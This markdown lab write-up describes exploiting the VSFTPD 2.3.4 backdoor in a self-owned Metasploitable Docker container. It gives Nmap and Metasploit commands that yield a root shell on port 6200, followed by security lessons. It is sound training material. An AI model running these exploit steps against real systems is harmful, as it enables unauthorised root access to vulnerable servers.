# VSFTPD 2.3.4 Backdoor — Local Docker Lab

## Objective and authorization

Validate the behavior of the known VSFTPD 2.3.4 backdoor in a deliberately vulnerable Metasploitable 2 container under my control. No external hosts were tested.

## Environment

| Role | Container | IP observed |
| --- | --- | --- |
| Attacker | `kali` | `172.18.0.2` |
| Target | `metasploitable` | `172.18.0.3` |

Both containers ran on the user-defined Docker bridge network `nauka`. The IPs above are from one lab session and should not be reused blindly.

## 1. Service discovery

A targeted Nmap scan confirmed that the target was reachable and TCP/21 was open:

```bash
nmap -Pn -p 21 metasploitable
```

Observed excerpt:

```text
Nmap scan report for metasploitable (172.18.0.3)
Host is up (0.00041s latency).
21/tcp open ftp
```

An open FTP port alone is **not proof of a vulnerability**. The subsequent Metasploit check reported an FTP banner identifying VSFTPD 2.3.4.

## 2. Metasploit module selection

```text
msfconsole
use exploit/unix/ftp/vsftpd_234_backdoor
show targets
show options
set RHOSTS metasploitable
set RPORT 21
```

Two targets were listed in this Metasploit version:

```text
0  Linux/Unix Command
1  Backdoor Command Shell
```

## 3. Troubleshooting target and payload settings

The initial configuration selected a fetch-based Meterpreter reverse TCP payload, which required `LHOST`. Trying `exploit` without it produced:

```text
Msf::OptionValidateError One or more options failed to validate: LHOST.
```

This was not a Docker DNS problem or a missing FTP port. It was a difference between the selected exploit target/payload configuration and the simpler backdoor shell workflow used in the learning material.

The module exposed the dedicated `Backdoor Command Shell` target. This variant matches the goal of connecting to the shell exposed by the backdoor, without the reverse-shell `LHOST` requirement.

```text
set TARGET 1
show options
exploit
```

## 4. Confirmed outcome

Selected excerpts from the successful run:

```text
FTP banner hints its vulnerable: 220 (vsFTPd 2.3.4)
The target appears to be vulnerable. vsftpd 2.3.4 banner detected; backdoor may be present
Backdoor has been spawned!
Found shell.
Command shell session 1 opened (172.18.0.2:44641 -> 172.18.0.3:6200)
```

Commands executed in the obtained shell:

```bash
whoami
id
uname -a
```

Observed output:

```text
root
uid=0(root) gid=0(root)
Linux a84584a3a038 6.19.14+kali-amd64 ... x86_64 GNU/Linux
```

**Result:** command execution as `root` **inside the Metasploitable container** was confirmed. This does **not** establish Docker host compromise.

## 5. What ports 21 and 6200 mean

- **TCP/21**: the initially exposed FTP service used to trigger the vulnerable backdoor behavior.
- **TCP/6200**: the separate shell endpoint opened by the backdoor on the target.
- **TCP/44641**: the local ephemeral source port on the attacker side in the observed connection.

This lab's successful session was not a reverse connection to `LHOST`: the attacker connected to the target's backdoor shell endpoint.

## 6. Security lessons

- Service/version detection is a starting point; validate whether the actual target is exploitable.
- An **exploit** triggers the weakness; the **payload** determines what is executed or how access is delivered; a **session** is the resulting connection or interaction.
- Metasploit module targets and payload compatibility affect required options.
- The Linux kernel displayed by `uname -a` is shared with the host, but container root is not automatically host root.
- In production, remove compromised software versions, use trusted images, minimize service exposure, and apply least privilege.

## 7. Next investigations

- [ ] Capture redacted Nmap `-sV` evidence for the FTP service
- [ ] Compare `Backdoor Command Shell` with reverse TCP payload requirements
- [ ] Document relevant mitigations and container-hardening controls
